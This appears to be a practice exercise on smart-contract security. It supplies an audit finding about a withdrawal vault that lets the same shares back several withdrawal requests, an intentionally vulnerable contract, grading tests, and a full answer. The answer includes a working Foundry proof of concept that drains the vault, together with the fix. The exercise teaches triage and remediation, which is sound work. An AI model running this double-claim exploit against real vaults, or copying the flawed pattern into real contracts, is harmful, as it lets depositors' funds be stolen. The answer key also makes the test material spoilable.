# Problem 1340: Proof of Concept From a Written Finding, Then the Fix

**Review task:** the starter compiles and runs, but it has a vulnerability. Find it, fix it and explain the fix.

- **Difficulty:** Hard
- **Topics:** audit finding to proof of concept, exploit and fix in one file, withdrawal queues, share accounting, `vm.warp`, `vm.prank`, exact revert data
- **Source:** Original · [OpenZeppelin: ERC20 _burn](https://docs.openzeppelin.com/contracts/5.x/api/token/erc20#ERC20-_burn-address-uint256-), [Foundry: warp](https://getfoundry.sh/reference/cheatcodes/warp), [Foundry: prank](https://getfoundry.sh/reference/cheatcodes/prank)

## Real-world context

**From job descriptions:** a security triager role on Nethermind's AuditAgent and AgentArena team that asks for triaging findings produced by AI tools and for writing proofs of concept ([Nethermind: Web3 Security Triager (AuditAgent & AgentArena)](https://cryptojobslist.com/jobs/web3-security-triager-auditagent-at-nethermind)).

A finding that cannot be reproduced is only an opinion. The triager turns the written report into a test that fails on the vulnerable code with a concrete loss, and the same test then becomes the regression check for the fix.

## Problem

This is the finding you received:

> **[H-01] Withdrawal requests do not take the shares out of circulation**
>
> **Location:** `WithdrawalVault1340.requestWithdraw` and `claim`.
>
> **Description:** `requestWithdraw(shares)` prices the request (`shares * totalAssets() / totalSupply()`) and queues it, but the caller keeps the shares. The only check is that the caller holds `shares`, and that is still true after the request. The same shares can therefore back a second request, from the same account or from an account they were transferred to. Every request is paid in full once its delay has passed.
>
> **Impact:** an attacker with one position can be paid for it several times; the vault runs out of tokens and the honest depositors cannot withdraw.
>
> **Recommendation:** take the shares out of circulation when the request is made, and do not count the tokens reserved for queued requests in `totalAssets()`.

`VulnerableWithdrawalVault1340` (given) is the contract as audited: ERC-20 shares, `deposit(assets)` (mints `assets` shares into an empty vault, otherwise `assets * totalSupply() / totalAssets()`), `requestWithdraw(shares) returns (id)` (queues a request that becomes claimable `DELAY` = 1 day later; reverts `InsufficientShares(have, requested)` when the caller holds fewer) and `claim(id)` (pays the queued assets to the caller). `totalAssets()` is the vault's token balance.

Part 1, the proof of concept. Complete `FindingPoC1340.run(vault, asset, attacker, accomplice) returns (uint256 profit)`. The attacker holds `1000e18` tokens and has approved the vault; the accomplice is a second address with no tokens and no shares; two honest depositors hold `600e18` and `400e18` shares. Reproduce the finding: the attacker deposits everything, gets paid for the same position twice (the second request comes from either account), waits out the delay, claims both requests, and `run` returns the tokens held by `attacker` and `accomplice` at the end minus the attacker's starting `1000e18`. Your PoC must use only the public functions of the interface `IWithdrawalVault1340`.

Part 2, the fix. `WithdrawalVault1340` starts as a copy of the vulnerable vault. Fix it as the recommendation says: `requestWithdraw` must take the shares out of circulation by burning them (the tests read `balanceOf` and `totalSupply()`), and the tokens reserved for queued requests must no longer count in `totalAssets()` (it returns the token balance minus the reserved amount; a claim releases its reservation). Pricing and the delay stay as they are, and the price of a request is computed from the totals before the shares leave circulation.

How you are graded. `FindingPoCTest1340` runs your PoC on the vulnerable vault (the attacker ends with `2000e18`, a profit of exactly `1000e18`, and the vault is empty), runs the same PoC on your fixed vault (it must now fail with `ERC20InsufficientBalance(attacker, 0, 1000e18)` if it moves the shares, or `InsufficientShares(0, 1000e18)` if it requests twice), and checks honest behaviour on the fixed vault: the exact payout of a request with accrued yield, and that queued requests neither inflate the share price nor block new deposits at the right price.

## Examples

```text
Alice deposits 600e18, Bob 400e18, the attacker 1000e18: vault 2000e18, shares 2000e18.
vulnerable vault:
  attacker requests 1000e18 shares (a claim of 1000e18), moves the shares to the accomplice, who requests again (1000e18)
  after 1 day both claim: 2000e18 in total, profit 1000e18, the vault holds 0, Alice and Bob are left with nothing
fixed vault:
  the first request burns the 1000e18 shares and reserves 1000e18 tokens; the transfer of shares reverts
  ERC20InsufficientBalance(attacker, 0, 1000e18)
honest flow on the fixed vault (Alice 600e18, Bob 400e18, then 100e18 tokens of yield are donated):
  Alice requests 600e18 shares -> claim of 600 * 1100 / 1000 = 660e18, her balance is 0 shares
  totalAssets() = 1100e18 - 660e18 = 440e18 with 400e18 shares in circulation: the price is still 1.1
```

## Constraints

- Do not change the interface or the given errors. The tests read `totalAssets()`, `totalSupply()`, `balanceOf` and `requests(account, id)` (`assets`, `readyAt`).
- The PoC needs the clock: `vm.warp(block.timestamp + vault.DELAY())`. Amounts stay below `1e30`.

## Hints

1. Write the PoC first and run it against the starter: it should succeed and show the profit. That is the red test; after the fix the same PoC must break.
2. `vm.prank(addr)` covers one call and `vm.startPrank(addr)` covers every call until `vm.stopPrank()`.
3. A reserved amount is a liability, not an asset: if a request is priced from a `totalAssets()` that still includes it, the next depositors are mispriced.

## Starter code

Write your code in [`solidity/src/practice/p1340_poc_from_finding_report.sol`](../solidity/src/practice/p1340_poc_from_finding_report.sol) (replace every `revert("Write your solution here");`, keep the tests unchanged), then run:

```bash
cd solidity
forge test --match-path src/practice/p1340_poc_from_finding_report.sol -vv
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";
import {CommonBase} from "forge-std/Base.sol";
import {StdAssertions} from "forge-std/StdAssertions.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {IERC20Errors} from "@openzeppelin/contracts/interfaces/draft-IERC6093.sol";

/// Given: the vault's asset.
contract Token1340 is ERC20 {
    constructor() ERC20("Asset", "AST") {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

interface IWithdrawalVault1340 {
    function DELAY() external view returns (uint256);
    function deposit(uint256 assets) external returns (uint256 shares);
    function requestWithdraw(uint256 shares) external returns (uint256 id);
    function claim(uint256 id) external;
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function totalAssets() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function requests(address account, uint256 id) external view returns (uint256 assets, uint256 readyAt);
}

/// Given: the vault as audited.
contract VulnerableWithdrawalVault1340 is ERC20 {
    error ZeroAmount();
    error InsufficientShares(uint256 have, uint256 requested);
    error NotReady(uint256 readyAt);
    error NoSuchRequest();

    struct Request {
        uint256 assets;
        uint256 readyAt;
    }

    uint256 public constant DELAY = 1 days;

    IERC20 public immutable asset;
    mapping(address => Request[]) public requests;

    constructor(IERC20 asset_) ERC20("Vault Share", "vSHR") {
        asset = asset_;
    }

    function totalAssets() public view returns (uint256) {
        return asset.balanceOf(address(this));
    }

    function deposit(uint256 assets) external returns (uint256 shares) {
        if (assets == 0) revert ZeroAmount();
        uint256 supply = totalSupply();
        shares = supply == 0 ? assets : assets * supply / totalAssets();
        asset.transferFrom(msg.sender, address(this), assets);
        _mint(msg.sender, shares);
    }

    function requestWithdraw(uint256 shares) external returns (uint256 id) {
        if (shares == 0) revert ZeroAmount();
        uint256 have = balanceOf(msg.sender);
        if (have < shares) revert InsufficientShares(have, shares);
        uint256 assets = shares * totalAssets() / totalSupply();
        requests[msg.sender].push(Request(assets, block.timestamp + DELAY));
        id = requests[msg.sender].length - 1;
    }

    function claim(uint256 id) external {
        Request memory request = requests[msg.sender][id];
        if (request.readyAt == 0) revert NoSuchRequest();
        if (block.timestamp < request.readyAt) revert NotReady(request.readyAt);
        delete requests[msg.sender][id];
        asset.transfer(msg.sender, request.assets);
    }
}

/// YOU fix this contract (the starter is the vulnerable vault).
contract WithdrawalVault1340 is ERC20 {
    error ZeroAmount();
    error InsufficientShares(uint256 have, uint256 requested);
    error NotReady(uint256 readyAt);
    error NoSuchRequest();

    struct Request {
        uint256 assets;
        uint256 readyAt;
    }

    uint256 public constant DELAY = 1 days;

    IERC20 public immutable asset;
    mapping(address => Request[]) public requests;

    constructor(IERC20 asset_) ERC20("Vault Share", "vSHR") {
        asset = asset_;
    }

    function totalAssets() public view returns (uint256) {
        return asset.balanceOf(address(this));
    }

    function deposit(uint256 assets) external returns (uint256 shares) {
        if (assets == 0) revert ZeroAmount();
        uint256 supply = totalSupply();
        shares = supply == 0 ? assets : assets * supply / totalAssets();
        asset.transferFrom(msg.sender, address(this), assets);
        _mint(msg.sender, shares);
    }

    function requestWithdraw(uint256 shares) external returns (uint256 id) {
        if (shares == 0) revert ZeroAmount();
        uint256 have = balanceOf(msg.sender);
        if (have < shares) revert InsufficientShares(have, shares);
        uint256 assets = shares * totalAssets() / totalSupply();
        requests[msg.sender].push(Request(assets, block.timestamp + DELAY));
        id = requests[msg.sender].length - 1;
    }

    function claim(uint256 id) external {
        Request memory request = requests[msg.sender][id];
        if (request.readyAt == 0) revert NoSuchRequest();
        if (block.timestamp < request.readyAt) revert NotReady(request.readyAt);
        delete requests[msg.sender][id];
        asset.transfer(msg.sender, request.assets);
    }
}

/// YOU write the proof of concept.
contract FindingPoC1340 is CommonBase, StdAssertions {
    function run(IWithdrawalVault1340 vault, IERC20 asset, address attacker, address accomplice)
        external
        returns (uint256 profit)
    {
        revert("Write your solution here");
    }
}

/// Given: grades the PoC on both vaults and the behaviour of the fix.
```

## Tests

<details>
<summary>Show the tests used to check your solution</summary>

```solidity
contract FindingPoCTest1340 is Test {
    address internal constant ALICE = address(0xA11CE);
    address internal constant BOB = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);
    address internal constant ACCOMPLICE = address(0xBAD2);

    Token1340 internal token;
    FindingPoC1340 internal poc;

    function setUp() public {
        token = new Token1340();
        poc = new FindingPoC1340();
    }

    function _deposit(IWithdrawalVault1340 vault, address who, uint256 amount) internal {
        token.mint(who, amount);
        vm.startPrank(who);
        token.approve(address(vault), amount);
        vault.deposit(amount);
        vm.stopPrank();
    }

    /// Alice 600e18, Bob 400e18, and the attacker holds 1000e18 with an allowance.
    function _world(IWithdrawalVault1340 vault) internal {
        _deposit(vault, ALICE, 600e18);
        _deposit(vault, BOB, 400e18);
        token.mint(ATTACKER, 1000e18);
        vm.prank(ATTACKER);
        token.approve(address(vault), type(uint256).max);
    }

    function _honest() internal returns (IWithdrawalVault1340 vault) {
        vault = IWithdrawalVault1340(address(new WithdrawalVault1340(token)));
        _deposit(vault, ALICE, 600e18);
        _deposit(vault, BOB, 400e18);
    }

    function test_the_poc_drains_the_vulnerable_vault() public {
        IWithdrawalVault1340 vault = IWithdrawalVault1340(address(new VulnerableWithdrawalVault1340(token)));
        _world(vault);
        uint256 profit = poc.run(vault, token, ATTACKER, ACCOMPLICE);
        assertEq(profit, 1000e18, "the attacker should gain exactly 1000e18");
        assertEq(token.balanceOf(ATTACKER) + token.balanceOf(ACCOMPLICE), 2000e18);
        assertEq(token.balanceOf(address(vault)), 0, "the vault should be empty");
    }

    function test_the_same_poc_fails_against_the_fixed_vault() public {
        IWithdrawalVault1340 vault = IWithdrawalVault1340(address(new WithdrawalVault1340(token)));
        _world(vault);
        try poc.run(vault, token, ATTACKER, ACCOMPLICE) returns (uint256 profit) {
            fail(string.concat("the PoC still profits: ", vm.toString(profit)));
        } catch (bytes memory reason) {
            bytes memory viaTransfer =
                abi.encodeWithSelector(IERC20Errors.ERC20InsufficientBalance.selector, ATTACKER, 0, 1000e18);
            bytes memory viaRequest =
                abi.encodeWithSelector(WithdrawalVault1340.InsufficientShares.selector, 0, 1000e18);
            assertTrue(
                keccak256(reason) == keccak256(viaTransfer) || keccak256(reason) == keccak256(viaRequest),
                "the PoC must fail on the second use of the shares"
            );
        }
    }

    function test_a_request_burns_the_shares_and_pays_the_price_with_yield() public {
        IWithdrawalVault1340 vault = _honest();
        token.mint(address(vault), 100e18);

        vm.prank(ALICE);
        uint256 id = vault.requestWithdraw(600e18);
        assertEq(vault.balanceOf(ALICE), 0, "the shares must leave Alice's balance");
        assertEq(vault.totalSupply(), 400e18);
        assertEq(vault.totalAssets(), 440e18, "1100e18 minus the 660e18 reserved");
        (uint256 assets, uint256 readyAt) = vault.requests(ALICE, id);
        assertEq(assets, 660e18);
        assertEq(readyAt, block.timestamp + 1 days);
    }

    function test_the_claim_waits_for_the_delay_and_releases_the_reservation() public {
        IWithdrawalVault1340 vault = _honest();
        vm.prank(ALICE);
        uint256 id = vault.requestWithdraw(600e18);
        assertEq(vault.balanceOf(ALICE), 0);

        vm.prank(ALICE);
        vm.expectRevert(abi.encodeWithSelector(WithdrawalVault1340.NotReady.selector, block.timestamp + 1 days));
        vault.claim(id);

        vm.warp(block.timestamp + 1 days);
        vm.prank(ALICE);
        vault.claim(id);
        assertEq(token.balanceOf(ALICE), 600e18);
        assertEq(token.balanceOf(address(vault)), 400e18);
        assertEq(vault.totalAssets(), 400e18, "nothing is reserved after the claim");
    }

    function test_queued_requests_do_not_distort_the_price_of_new_deposits() public {
        IWithdrawalVault1340 vault = _honest();
        vm.prank(ALICE);
        vault.requestWithdraw(600e18);

        _deposit(vault, address(0xCA201), 400e18);
        assertEq(vault.balanceOf(address(0xCA201)), 400e18, "the share price must still be 1");
        assertEq(vault.totalAssets(), 800e18);

        vm.prank(BOB);
        uint256 id = vault.requestWithdraw(400e18);
        (uint256 assets,) = vault.requests(BOB, id);
        assertEq(assets, 400e18, "Bob is paid at the same price");
    }
}
```

</details>

## Answer

<details>
<summary>Show the answer</summary>

**Idea:** the vault records a claim on tokens but leaves the claim's backing (the shares) in circulation, so one position can be sold again and again. The fix moves the position out of the share supply and the tokens out of `totalAssets()` at the same moment: `requestWithdraw` burns the shares and adds the priced amount to `pendingAssets`, `totalAssets()` subtracts `pendingAssets`, `claim` releases it. Pricing uses the totals before the burn, so a request is paid at the price it was made at, and queued requests do not distort the price for everyone else. The PoC is the reproduction of the finding: deposit, request, move the shares, request again, wait, claim twice; against the fixed vault it dies at the step that reuses the shares.

**Solidity concepts:**

- An ERC-20 balance check does not consume anything; only a burn or an escrow transfer removes the shares from the account
  ([ERC20 `_burn`](https://docs.openzeppelin.com/contracts/5.x/api/token/erc20#ERC20-_burn-address-uint256-)).
- Accounting for reserved amounts: assets that are owed to queued requests must be subtracted from the assets that back the remaining shares.
- `vm.warp` moves `block.timestamp` so that a delay can be waited out without sleeping
  ([warp](https://getfoundry.sh/reference/cheatcodes/warp)).
- `vm.prank` and `vm.startPrank` choose `msg.sender` of the calls that follow
  ([prank](https://getfoundry.sh/reference/cheatcodes/prank)).
- A custom error with arguments is part of the revert data, so a test can assert the exact values
  ([errors](https://docs.soliditylang.org/en/latest/contracts.html#errors)).

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";
import {CommonBase} from "forge-std/Base.sol";
import {StdAssertions} from "forge-std/StdAssertions.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {IERC20Errors} from "@openzeppelin/contracts/interfaces/draft-IERC6093.sol";

/// Given: the vault's asset.
contract Token1340 is ERC20 {
    constructor() ERC20("Asset", "AST") {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

interface IWithdrawalVault1340 {
    function DELAY() external view returns (uint256);
    function deposit(uint256 assets) external returns (uint256 shares);
    function requestWithdraw(uint256 shares) external returns (uint256 id);
    function claim(uint256 id) external;
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function totalAssets() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function requests(address account, uint256 id) external view returns (uint256 assets, uint256 readyAt);
}

/// Given: the vault as audited.
contract VulnerableWithdrawalVault1340 is ERC20 {
    error ZeroAmount();
    error InsufficientShares(uint256 have, uint256 requested);
    error NotReady(uint256 readyAt);
    error NoSuchRequest();

    struct Request {
        uint256 assets;
        uint256 readyAt;
    }

    uint256 public constant DELAY = 1 days;

    IERC20 public immutable asset;
    mapping(address => Request[]) public requests;

    constructor(IERC20 asset_) ERC20("Vault Share", "vSHR") {
        asset = asset_;
    }

    function totalAssets() public view returns (uint256) {
        return asset.balanceOf(address(this));
    }

    function deposit(uint256 assets) external returns (uint256 shares) {
        if (assets == 0) revert ZeroAmount();
        uint256 supply = totalSupply();
        shares = supply == 0 ? assets : assets * supply / totalAssets();
        asset.transferFrom(msg.sender, address(this), assets);
        _mint(msg.sender, shares);
    }

    function requestWithdraw(uint256 shares) external returns (uint256 id) {
        if (shares == 0) revert ZeroAmount();
        uint256 have = balanceOf(msg.sender);
        if (have < shares) revert InsufficientShares(have, shares);
        uint256 assets = shares * totalAssets() / totalSupply();
        requests[msg.sender].push(Request(assets, block.timestamp + DELAY));
        id = requests[msg.sender].length - 1;
    }

    function claim(uint256 id) external {
        Request memory request = requests[msg.sender][id];
        if (request.readyAt == 0) revert NoSuchRequest();
        if (block.timestamp < request.readyAt) revert NotReady(request.readyAt);
        delete requests[msg.sender][id];
        asset.transfer(msg.sender, request.assets);
    }
}

/// YOU fix this contract (the starter is the vulnerable vault).
contract WithdrawalVault1340 is ERC20 {
    error ZeroAmount();
    error InsufficientShares(uint256 have, uint256 requested);
    error NotReady(uint256 readyAt);
    error NoSuchRequest();

    struct Request {
        uint256 assets;
        uint256 readyAt;
    }

    uint256 public constant DELAY = 1 days;

    IERC20 public immutable asset;
    uint256 public pendingAssets;
    mapping(address => Request[]) public requests;

    constructor(IERC20 asset_) ERC20("Vault Share", "vSHR") {
        asset = asset_;
    }

    function totalAssets() public view returns (uint256) {
        return asset.balanceOf(address(this)) - pendingAssets;
    }

    function deposit(uint256 assets) external returns (uint256 shares) {
        if (assets == 0) revert ZeroAmount();
        uint256 supply = totalSupply();
        shares = supply == 0 ? assets : assets * supply / totalAssets();
        asset.transferFrom(msg.sender, address(this), assets);
        _mint(msg.sender, shares);
    }

    function requestWithdraw(uint256 shares) external returns (uint256 id) {
        if (shares == 0) revert ZeroAmount();
        uint256 have = balanceOf(msg.sender);
        if (have < shares) revert InsufficientShares(have, shares);
        uint256 assets = shares * totalAssets() / totalSupply();
        _burn(msg.sender, shares);
        pendingAssets += assets;
        requests[msg.sender].push(Request(assets, block.timestamp + DELAY));
        id = requests[msg.sender].length - 1;
    }

    function claim(uint256 id) external {
        Request memory request = requests[msg.sender][id];
        if (request.readyAt == 0) revert NoSuchRequest();
        if (block.timestamp < request.readyAt) revert NotReady(request.readyAt);
        delete requests[msg.sender][id];
        pendingAssets -= request.assets;
        asset.transfer(msg.sender, request.assets);
    }
}

/// YOU write the proof of concept.
contract FindingPoC1340 is CommonBase, StdAssertions {
    function run(IWithdrawalVault1340 vault, IERC20 asset, address attacker, address accomplice)
        external
        returns (uint256 profit)
    {
        uint256 start = asset.balanceOf(attacker);
        vm.startPrank(attacker);
        uint256 shares = vault.deposit(start);
        uint256 firstId = vault.requestWithdraw(shares);
        vault.transfer(accomplice, shares);
        vm.stopPrank();

        vm.prank(accomplice);
        uint256 secondId = vault.requestWithdraw(shares);

        vm.warp(block.timestamp + vault.DELAY());
        vm.prank(attacker);
        vault.claim(firstId);
        vm.prank(accomplice);
        vault.claim(secondId);

        profit = asset.balanceOf(attacker) + asset.balanceOf(accomplice) - start;
    }
}

/// Given: grades the PoC on both vaults and the behaviour of the fix.
```

Full tested solution: [`solidity/src/solutions/p1340_poc_from_finding_report.sol`](../solidity/src/solutions/p1340_poc_from_finding_report.sol)

</details>
